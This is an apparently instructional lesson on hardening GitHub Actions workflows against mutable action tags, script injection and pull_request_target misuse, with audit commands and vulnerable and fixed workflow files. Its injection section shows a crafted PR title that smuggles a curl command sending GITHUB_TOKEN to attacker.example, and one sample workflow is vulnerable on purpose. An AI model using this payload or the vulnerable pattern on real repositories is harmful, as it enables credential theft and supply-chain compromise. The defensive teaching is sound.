# Hardening the Supply Chain: Pinning, Injection, and Self-Hosted Runners

> **Defense built from understanding the attacks**: A CI pipeline has write access to your code and credentials — treat it like the attack surface it is.

**Tier:** Expert  ·  **Lesson handle:** Audit a workflow for three vulnerability classes — a tag-pinned third-party action (repin to a full SHA), an untrusted input interpolated directly into a `run` step (refactor to pass it through `env`), and an over-broad `permissions`/`pull_request_target` combination — fix all three, and write up why a self-hosted runner would change your threat model.

---

## Intuition

Picture a software factory: raw materials come in one end, a signed, tested product ships out the other. You trust the machines, the tools, and the workers. Now imagine a stranger walks in through the loading dock, claims they are a certified inspector, and asks to use the welding torch unsupervised. The factory owner would want to see credentials pinned to a verifiable identity — not a business card that anyone could have printed.

Your GitHub Actions workflow is that factory. Every `uses:` line is an outside contractor walking in the door. Every `${{ github.event.pull_request.title }}` interpolated directly into a shell script is a stranger speaking commands through a microphone connected straight to the welding torch. And a self-hosted runner is a machine that stranger can walk back to tomorrow, because it was never wiped clean.

The three vulnerability classes this lesson covers are not exotic CVEs. They are structural problems that arise from treating a build pipeline as "just automation" rather than as a security boundary:

1. **Mutable action tags** — `uses: actions/checkout@v4` pins to a tag. Tags can be moved. Yesterday's `v4` and tomorrow's `v4` can be completely different code.
2. **Script injection** — `${{ github.event.issue.title }}` inside a `run:` block is user-controlled input running directly in your shell.
3. **`pull_request_target` + broad token** — this trigger runs in the context of the *base* branch and receives the full `GITHUB_TOKEN` — even when the PR comes from a fork you have never seen before.

Self-hosted runners weave through all three because they change the blast radius: a compromised step on a GitHub-hosted ephemeral runner dies with the VM; on a persistent self-hosted runner, it may leave a backdoor.

---

## What's Actually Happening

### Why Tags Are Not Pins

A Git tag is a ref, like a branch. The owner of the repository containing that action can force-push the tag to point at any commit, at any time, with no warning. When your workflow runs `uses: some-org/some-action@v2`, GitHub resolves that tag to a commit SHA at the moment the job starts. If the tag has been silently moved to new code — whether by a malicious actor who compromised the action's repo, or by an honest author doing an in-place patch — your workflow runs that new code.

A full 40-character commit SHA (`uses: some-org/some-action@a1b2c3d4...`) is immutable. That exact tree of code is cryptographically identified by the SHA. If the upstream repo is deleted and re-created with a different history, GitHub will refuse to check out that SHA because it no longer exists. This is not a guarantee of good code — you still must audit what you pinned — but it is a guarantee of *identical* code on every run.

GitHub's own Security Hardening guide recommends pinning to full SHAs for this reason. Tools like `dependabot` and `pin-github-action` automate the maintenance burden of keeping those SHAs up to date without reverting to mutable tags.

### How Script Injection Works

GitHub Actions templates evaluate `${{ ... }}` expressions before the shell ever sees the `run:` block. The result is interpolated as a literal string. This means:

```yaml
- run: echo "PR title is ${{ github.event.pull_request.title }}"
```

If a PR is opened with the title:

```
foo"; curl https://attacker.example/exfil?token=$GITHUB_TOKEN; echo "
```

The rendered shell command is:

```bash
echo "PR title is foo"; curl https://attacker.example/exfil?token=$GITHUB_TOKEN; echo ""
```

The attacker's `curl` runs in your CI environment, with access to every secret and environment variable the job has. This is not a hypothetical: real-world supply chain attacks have used exactly this vector against open-source projects, exfiltrating tokens and publishing tampered packages.

```mermaid
sequenceDiagram
    participant Attacker as PR Author
    participant Templater as "Expression templater"
    participant Shell as CI Shell
    participant Token as GITHUB_TOKEN
    Attacker->>Templater: Open PR with crafted title
    Templater->>Shell: Interpolate title as literal text into run block
    Shell->>Shell: echo runs, then attacker's injected curl runs
    Shell->>Token: Read token from environment
    Shell->>Attacker: Exfiltrate token to attacker.example
```

*The title is templated in before the shell ever sees it, so quoting inside the title breaks out of the intended command.*

The fix is indirection: never interpolate `${{ }}` expressions into a `run:` block. Instead, assign the expression to an environment variable, and let the shell read the variable:

```yaml
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "PR title is $PR_TITLE"
```

The shell now sees `PR_TITLE` as data, not code. A title containing semicolons, backticks, or `$(...)` is just a string value. No injection is possible.

### The `pull_request_target` Trap

`pull_request_target` was introduced so that workflows could safely comment on pull requests from forks — a fork PR triggers `pull_request` with a read-only token and no secrets, which means it cannot post comments or update check statuses. `pull_request_target` solves this by running in the context of the *target* (base) repository, giving it write access and secrets.

The danger is the word "target." The code that runs is still yours — the workflow file from your base branch. But **if that workflow checks out the fork's code and runs it**, you have handed a stranger your write token. The classic mistake:

```yaml
# DANGEROUS
on: pull_request_target

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}  # checks out fork code
      - run: npm test  # runs fork's package.json scripts with write token available
```

A malicious PR can modify `package.json` or any script to exfiltrate `GITHUB_TOKEN`, which in this context has write access to the base repo.

```mermaid
sequenceDiagram
    participant Fork as Fork PR Author
    participant Trigger as "pull_request_target trigger"
    participant Checkout as actions/checkout
    participant Token as "GITHUB_TOKEN, write"
    participant Test as "npm test"
    Fork->>Trigger: Open PR from fork, base repo context
    Trigger->>Token: Grant write token and secrets
    Trigger->>Checkout: ref = pull_request.head.sha
    Checkout->>Checkout: Check out fork's own code
    Checkout->>Test: Run fork's package.json scripts
    Test->>Token: Malicious script reads and exfiltrates token
```

*The trigger's write token belongs to the base repo, but the code executing with it came from the fork.*

The safe pattern separates the privileged and unprivileged parts into distinct jobs or workflows: a `pull_request` workflow (no write token, no secrets) does all the code execution, then a `pull_request_target` workflow (write token, secrets) does only the privileged action (posting a comment, updating a status) using only pre-computed artifacts — never by checking out or running fork code.

### Self-Hosted Runners: A Different Threat Model

GitHub-hosted runners are ephemeral VMs provisioned fresh for each job and destroyed afterward. Any malicious code a compromised step runs has a maximum blast radius of that single job's lifetime. Secrets may be exfiltrated, but no persistent access is left behind.

Self-hosted runners are machines you operate. They may be:

- **Persistent** — the same VM runs job after job. A compromised step can plant files, add cron jobs, or install backdoors that survive into future jobs (possibly for different repos or teams if the runner is shared).
- **Shared** — a single runner fleet services multiple repositories or multiple teams. Lateral movement from one repo's job to another becomes possible.
- **Privileged** — if the runner process has broad system permissions, a compromised step may escalate to affect the host OS, not just the workspace.

For public repositories especially, self-hosted runners are a severe risk: any contributor can open a pull request, which (depending on your configuration) may trigger your workflow on your own machine, running untrusted code with whatever privileges your runner process has.

The mitigations are:
- **Ephemeral runners** — provision a fresh runner VM per job (using runner orchestrators like the actions-runner-controller for Kubernetes, or cloud instance templates). The runner registers, runs exactly one job, and is destroyed.
- **Isolation** — run jobs inside containers or VMs on the runner host, never directly on the host OS.
- **Separate fleets** — never share a runner pool between public repos (untrusted PRs) and private repos or sensitive deploy workflows.
- **Least-privilege runner identity** — the runner process should have minimal OS permissions; cloud credentials should be scoped to what that runner's job type needs.

### Org-Level Policy

GitHub allows organizations to restrict which actions workflows may use:

- **Allow all actions** — no restriction (default for many orgs, highest risk).
- **Allow local actions only** — workflows may only reference actions from `.github/` within the same repo or actions created by GitHub itself.
- **Allow selected actions** — an allowlist by owner, repo, or SHA pattern.

Pairing an allowlist with SHA pinning gives you the strongest posture: you approve a specific action at a specific revision, and any attempt to use something outside that list fails at queue time, before a single line of code runs.

---

## The Workflow (Copy This)

This is the three-fix audit procedure. Run it against any workflow file you are responsible for.

**1. Identify all `uses:` lines and classify their pin.**

```bash
grep -n 'uses:' .github/workflows/*.yml
```

For each result, classify:

| Form | Risk |
|---|---|
| `uses: owner/action@v1` | High — mutable tag |
| `uses: owner/action@main` | Critical — mutable branch |
| `uses: owner/action@a1b2c3d...` | Low — immutable SHA |
| `uses: owner/action@a1b2c3d... # v1.2.3` | Best — immutable SHA with readable comment |

**2. For every mutable tag, resolve it to a SHA and repin.**

On the action's GitHub page, navigate to the tag in the releases or tags tab. Copy the full commit SHA shown for that tag. Then update your workflow:

```yaml
# Before
- uses: actions/setup-node@v4

# After
- uses: actions/setup-node@1a4442cacd436585916779262731d1d9d63ad3e2  # v4.0.0
```

The comment preserving the human-readable version name is not optional niceties — it is how you know what to upgrade to next time.

**3. Scan for `${{ }}` expressions inside `run:` blocks.**

```bash
grep -n '\${{' .github/workflows/*.yml | grep -i 'run\|script\|cmd'
```

More precisely, look for any `run:` step whose body contains `${{`:

```bash
awk '/^\s+run:/{found=1} found && /\$\{\{/{print FILENAME ":" NR ": " $0} /^\s+[a-z]/{if(!/run:/)found=0}' .github/workflows/*.yml
```

For every hit, determine whether the interpolated value comes from a source a PR author could control:

- `github.event.pull_request.title` — controlled by PR author. **Dangerous.**
- `github.event.issue.body` — controlled by issue author. **Dangerous.**
- `github.event.pull_request.head.sha` — controlled by PR author. **Dangerous in `run:` — though if used as a git ref, the shell still receives it verbatim without injection risk as long as you quote correctly; using `env:` indirection is still the right habit.**
- `github.sha` — the SHA of the merge commit for the base branch. **Low risk, but adopt the habit of using `env:` anyway.**
- `secrets.MY_SECRET` — never interpolate secrets into `run:` blocks directly; use `env:`.

**4. Refactor every dangerous interpolation through `env:`.**

```yaml
# Before — injection vector
- name: Post comment body to log
  run: echo "Issue body: ${{ github.event.issue.body }}"

# After — safe
- name: Post comment body to log
  env:
    ISSUE_BODY: ${{ github.event.issue.body }}
  run: echo "Issue body: $ISSUE_BODY"
```

**5. Audit every `pull_request_target` trigger.**

```bash
grep -rn 'pull_request_target' .github/workflows/
```

For each result, verify:

- Does the workflow check out any code? If so, is it explicitly the base SHA (`github.sha` or the ref of the base branch), never the fork head?
- Does the workflow run any scripts, npm commands, or build steps against checked-out code? If yes and the trigger is `pull_request_target`, this is almost certainly a vulnerability. Split it.
- Is `permissions:` scoped to the minimum needed? A `pull_request_target` workflow that only needs to post a comment should have `pull-requests: write` and nothing else.

**6. Audit the top-level `permissions:` block.**

Every workflow file should begin with an explicit `permissions:` block. If it is absent, the workflow inherits the organization or repository default — which for many repositories is `read-all` and for some legacy repos is `write-all`.

```yaml
# At the top of every workflow file
permissions:
  contents: read        # allow checkout
  pull-requests: write  # only if this workflow posts PR comments

# All other permissions default to none
```

If a job needs broader permissions than the rest, set permissions at the job level, not the workflow level.

**7. Document your self-hosted runner threat model (if applicable).**

Answer these questions and record the decisions:

- Are runners ephemeral (destroyed after one job) or persistent?
- Are runners shared across repos or dedicated?
- Do any public repositories trigger workflows on self-hosted runners?
- What OS-level privileges does the runner process have?
- Are jobs isolated inside containers or VMs on the runner host?

If any answer indicates a gap, address the highest-risk gap first (public repo + persistent runner is the worst combination).

---

## Produce the Artifact

Below is a deliberately vulnerable workflow. Your task is to find and fix all three vulnerability classes, then add a written threat model note for the self-hosted runner scenario.

### The Vulnerable Workflow

```yaml
# .github/workflows/pr-check.yml
name: PR Check

on:
  pull_request_target:
    types: [opened, synchronize]

jobs:
  lint-and-comment:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}

      - uses: actions/setup-node@v4

      - name: Install dependencies
        run: npm ci

      - name: Run linter
        run: npm run lint

      - name: Log PR metadata
        run: |
          echo "PR by: ${{ github.event.pull_request.user.login }}"
          echo "Branch: ${{ github.event.pull_request.head.ref }}"
          echo "Title: ${{ github.event.pull_request.title }}"

      - name: Post result comment
        uses: actions/github-script@v6
        with:
          script: |
            github.rest.issues.createComment({
              issue_number: context.issue.number,
              owner: context.repo.owner,
              repo: context.repo.repo,
              body: 'Lint passed!'
            })
```

**Vulnerabilities present:**

1. `actions/checkout@v4` and `actions/setup-node@v4` and `actions/github-script@v6` — all tag-pinned.
2. Three `${{ github.event.pull_request.* }}` expressions interpolated directly into a `run:` block — script injection.
3. `pull_request_target` trigger with `ref: ${{ github.event.pull_request.head.sha }}` — checks out fork code with write token available; no `permissions:` block scoping the token.

### The Fixed Workflow

```yaml
# .github/workflows/pr-check.yml
name: PR Check

# ARCHITECTURE NOTE:
# pull_request_target gives us a write token so we can post comments on fork PRs.
# To prevent that write token from being exposed to untrusted fork code, we split
# concerns: privileged actions (posting the comment) are done in a separate
# workflow triggered by workflow_run, which never checks out fork code.
#
# This file is restructured to use the standard pull_request trigger (read-only token)
# for all code execution, and a companion workflow for the privileged comment post.

on:
  pull_request:
    types: [opened, synchronize]

permissions:
  contents: read  # checkout only; no write access to the repo

jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      # Pinned to full SHA; tag preserved in comment for readability.
      # Verify the SHA on the releases page before trusting it.
      - uses: actions/checkout@<FULL-SHA-HERE>  # v4.x.x

      - uses: actions/setup-node@<FULL-SHA-HERE>  # v4.x.x

      - name: Install dependencies
        run: npm ci

      - name: Run linter
        run: npm run lint

      - name: Log PR metadata
        # Untrusted input is passed through env vars, never interpolated into the shell.
        env:
          PR_AUTHOR: ${{ github.event.pull_request.user.login }}
          PR_BRANCH: ${{ github.event.pull_request.head.ref }}
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: |
          echo "PR by: $PR_AUTHOR"
          echo "Branch: $PR_BRANCH"
          echo "Title: $PR_TITLE"
```

```yaml
# .github/workflows/pr-comment.yml
name: Post PR Comment

# This workflow runs AFTER the lint check completes (via workflow_run).
# It has pull_request_target-equivalent write access but NEVER checks out
# or executes fork code. It only reads the conclusion of the upstream run.

on:
  workflow_run:
    workflows: ["PR Check"]
    types: [completed]

permissions:
  pull-requests: write  # only permission needed to post a comment
  contents: read

jobs:
  comment:
    runs-on: ubuntu-latest
    if: ${{ github.event.workflow_run.conclusion == 'success' }}
    steps:
      - uses: actions/github-script@<FULL-SHA-HERE>  # v7.x.x
        with:
          script: |
            const prNumber = context.payload.workflow_run.pull_requests[0]?.number;
            if (!prNumber) return;
            await github.rest.issues.createComment({
              issue_number: prNumber,
              owner: context.repo.owner,
              repo: context.repo.repo,
              body: 'Lint passed!'
            });
```

```mermaid
sequenceDiagram
    participant Fork as Fork PR Author
    participant Lint as "PR Check, pull_request"
    participant Runner as "workflow_run trigger"
    participant Comment as "Post PR Comment, pull_request_target-equivalent"
    Fork->>Lint: Open PR from fork
    Lint->>Lint: Checkout fork code, run lint, read-only token
    Lint->>Runner: Workflow completes
    Runner->>Comment: Fire workflow_run, no fork code checked out
    Comment->>Fork: Post "Lint passed" comment, write token
```

*The write token and the fork's code never exist in the same job.*

**Threat model note — self-hosted runners:**

> If we were to replace `runs-on: ubuntu-latest` with a self-hosted runner, the threat model changes in two important ways:
>
> First, the runner persists. Even with the `pull_request` trigger (no write token, no secrets), a compromised step could plant a backdoor file that affects future jobs on the same machine — including jobs from other workflows that do have secrets.
>
> Second, if the runner is shared with privileged workflows (e.g., a deploy job that uses OIDC cloud credentials), lateral movement from a malicious PR to those credentials becomes plausible even though the two workflows have different token scopes.
>
> Mitigations if self-hosted runners are required: (a) use an ephemeral runner that provisions fresh per job (actions-runner-controller or a cloud instance template); (b) run PR-triggered jobs in isolated Docker containers on the runner host so that any malicious writes are contained; (c) maintain a separate runner pool for untrusted-code jobs versus privileged deploy jobs, with no shared infrastructure between them.

---

## Pitfalls

### Pitfall 1: Pinning the action but not the action's dependencies

When you pin `uses: actions/setup-node@<SHA>`, you pin *that* action's code. But the action itself may internally call `npm install`, download binaries from a URL, or use other actions with their own mutable pins. You cannot fully control transitive dependencies — this is why auditing *which* actions you allow (org allowlist) matters as much as pinning the ones you do use.

**Fix:** Prefer actions with small, well-audited dependency trees. Read the action's source at the pinned SHA. Be especially skeptical of actions that download arbitrary binaries at runtime.

### Pitfall 2: Using `env:` indirection for secrets but logging the env var

The `env:` indirection is not magic — it only prevents injection at the template-evaluation stage. If you then do `run: echo $MY_SECRET`, you have just printed a secret to the log. GitHub Actions masks values from the `secrets` context automatically in logs, but env vars assigned from secrets are not always masked if they differ in whitespace or encoding.

**Fix:** Never log secrets, even from env vars. Treat any env var that received a secret value as itself sensitive. GitHub's automatic masking is a safety net, not a permission slip.

### Pitfall 3: Thinking `pull_request` is always safe because the token is read-only

`pull_request` triggers from a fork run with a read-only `GITHUB_TOKEN` and no access to repo secrets. But if you have misconfigured your repository to pass secrets to fork PRs (this is not the default but is configurable), or if your self-hosted runner has ambient credentials in the environment, the read-only token is not the whole story.

**Fix:** Audit the full environment a fork PR's job runs in: check secrets access settings, check runner ambient credentials (env vars, credential files, IAM roles on cloud runners), and confirm the token scope with `permissions:`.

### Pitfall 4: The SHA comment drifts and becomes the source of truth

Over time, maintainers update the SHA to a new commit but forget to update the comment, or vice versa. The SHA is correct but the comment says `v3` when the SHA is actually a `v4` commit. Someone reads the comment, believes they are running `v3`, and makes a decision based on that belief.

**Fix:** Automate SHA management with Dependabot (`update-type: version-update:semver-patch` in `.github/dependabot.yml` for the `github-actions` ecosystem). Dependabot will open PRs that update both the SHA and the comment together, keeping them in sync.

```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: "github-actions"
    directory: "/"
    schedule:
      interval: "weekly"
```

### Pitfall 5: Fixing injection in `run:` blocks but missing `with:` inputs

The `env:` indirection applies to `run:` steps. But `uses:` steps receive inputs via `with:`. Some actions pass those inputs directly to shell commands internally. If an action does `core.exec(inputs.command)` without sanitization, your `with: command: ${{ github.event.issue.body }}` is still an injection vector — it's just in the action's code rather than yours.

**Fix:** Read the source of any action you use (at its pinned SHA). Be particularly skeptical of actions whose inputs are described as "command," "script," "args," or "expression." Prefer actions that treat inputs as data, not as commands.

### Pitfall 6: `pull_request_target` used "just for a label"

A common rationalization: "We only use `pull_request_target` so we can label the PR. We don't check out any code." This is safe *today*, but workflows accumulate steps. Six months later someone adds a `run: npm test` step, and nobody notices the trigger is `pull_request_target` because the workflow file is several hundred lines long.

**Fix:** If you must use `pull_request_target`, add a comment at the top of the file explaining why, what it must never do (check out or execute fork code), and link to documentation. Add a CI check that scans workflow files for this combination.

### Pitfall 7: Believing ephemeral GitHub-hosted runners are perfectly isolated

GitHub-hosted runners share infrastructure with other GitHub users' jobs. They are isolated via VMs, not containers, and GitHub has hardened them significantly. But "VM isolation" is not the same as "air-gapped." Side-channel attacks, hypervisor vulnerabilities, and shared metadata endpoints are all theoretical vectors that have precedent in cloud environments.

**Fix:** For extremely sensitive workloads (signing release artifacts, handling private keys), consider dedicated self-hosted runners that are ephemeral and isolated, rather than GitHub-hosted runners — but only with the ephemerality and isolation mitigations fully in place.

---

## Terms Used

**Commit SHA pin**
A `uses:` reference in the form `owner/action@<40-hex-characters>`. Immutable: identifies a specific Git tree that cannot be changed without changing the SHA.

**Mutable tag**
A Git tag that can be force-pushed to a different commit. `uses: actions/foo@v2` is mutable because the repo owner can move `v2` to any commit at any time.

**Script injection**
A class of vulnerability where user-controlled input (a PR title, issue body, or branch name) is interpolated into a shell command via `${{ }}` template expressions, allowing the input to execute arbitrary shell code.

**`env:` indirection**
The pattern of assigning a `${{ }}` expression to a named environment variable and reading that variable in the shell, so that the shell sees the value as data rather than code.

**`pull_request_target`**
A trigger that runs in the context of the base (target) repository, granting the workflow write permissions and access to secrets — even when the triggering PR comes from a fork.

**`workflow_run`**
A trigger that fires when another named workflow completes. Used to separate unprivileged code-execution workflows (triggered by `pull_request`) from privileged post-processing workflows (posting comments, updating statuses) that need write access.

**Self-hosted runner**
A machine you provision and register to run Actions jobs, as opposed to GitHub-hosted ephemeral VMs. The runner process persists across jobs unless you configure it as ephemeral.

**Ephemeral runner**
A self-hosted runner configured to de-register and be destroyed after completing exactly one job. Each new job gets a fresh, uncontaminated environment.

**Org-level action allowlist**
A GitHub organization setting that restricts which actions workflows are permitted to use, by owner, repo, or specific SHA pattern.

**Dependabot for Actions**
A Dependabot configuration (`package-ecosystem: github-actions`) that opens automated PRs to update action SHAs and comments when new versions of pinned actions are released.

**Ambient credentials**
Cloud credentials or tokens present in a runner's environment (via env vars, credential files, or IAM roles) that are available to any job running on that runner, regardless of that job's own secrets configuration.

**Lateral movement**
A post-compromise technique where an attacker uses access gained in one context (one job, one repo's workflow) to gain access to a different context (another job, another repo's secrets or infrastructure).

---

## Going Deeper

The three vulnerability classes this lesson covered — mutable pins, injection, and `pull_request_target` misuse — each have a richer literature:

**On supply chain attacks and pinning:** The SLSA framework (Supply chain Levels for Software Artifacts) describes a graduated set of supply-chain integrity guarantees, with Actions pinning as one of its baseline requirements. GitHub's own Security Hardening for GitHub Actions documentation is the authoritative reference for the specifics covered here; read it alongside this lesson, as GitHub updates it as new attack patterns emerge.

**On injection:** CodeQL has a query pack specifically for Actions injection (`security-and-quality` suite). Running CodeQL on your `.github/workflows/` directory will catch injection patterns that manual review misses, especially in complex multi-line `run:` blocks.

**On `pull_request_target`:** The GitHub Security Lab has published incident retrospectives on real-world exploits of this trigger. Searching their blog for "pwn requests" will surface these. The term "pwn request" is the community name for this attack class.

**On self-hosted runners:** The actions-runner-controller project (for Kubernetes) is the most widely used approach to ephemeral self-hosted runners at scale. If your organization is already on Kubernetes, it is worth evaluating over static runner fleets.

**On org-level policy:** GitHub's "Enterprise" tier adds policy controls that enforce action allowlists and required workflow patterns across all repositories in an organization, without relying on per-repo configuration. This is the governance layer the next and final rung will build on.

**Bridge to L10:** You now know how to harden a single pipeline against the most common attack classes. The final rung — *The Architect: Designing Fast, Observable Pipelines at Org Scale* — zooms out to the organization level: how do you enforce these policies across hundreds of repositories, measure pipeline health and cost, find the critical path, and make deliberate tradeoffs between speed, safety, and money? The individual hardening skills you have here become org-level policy instruments there.
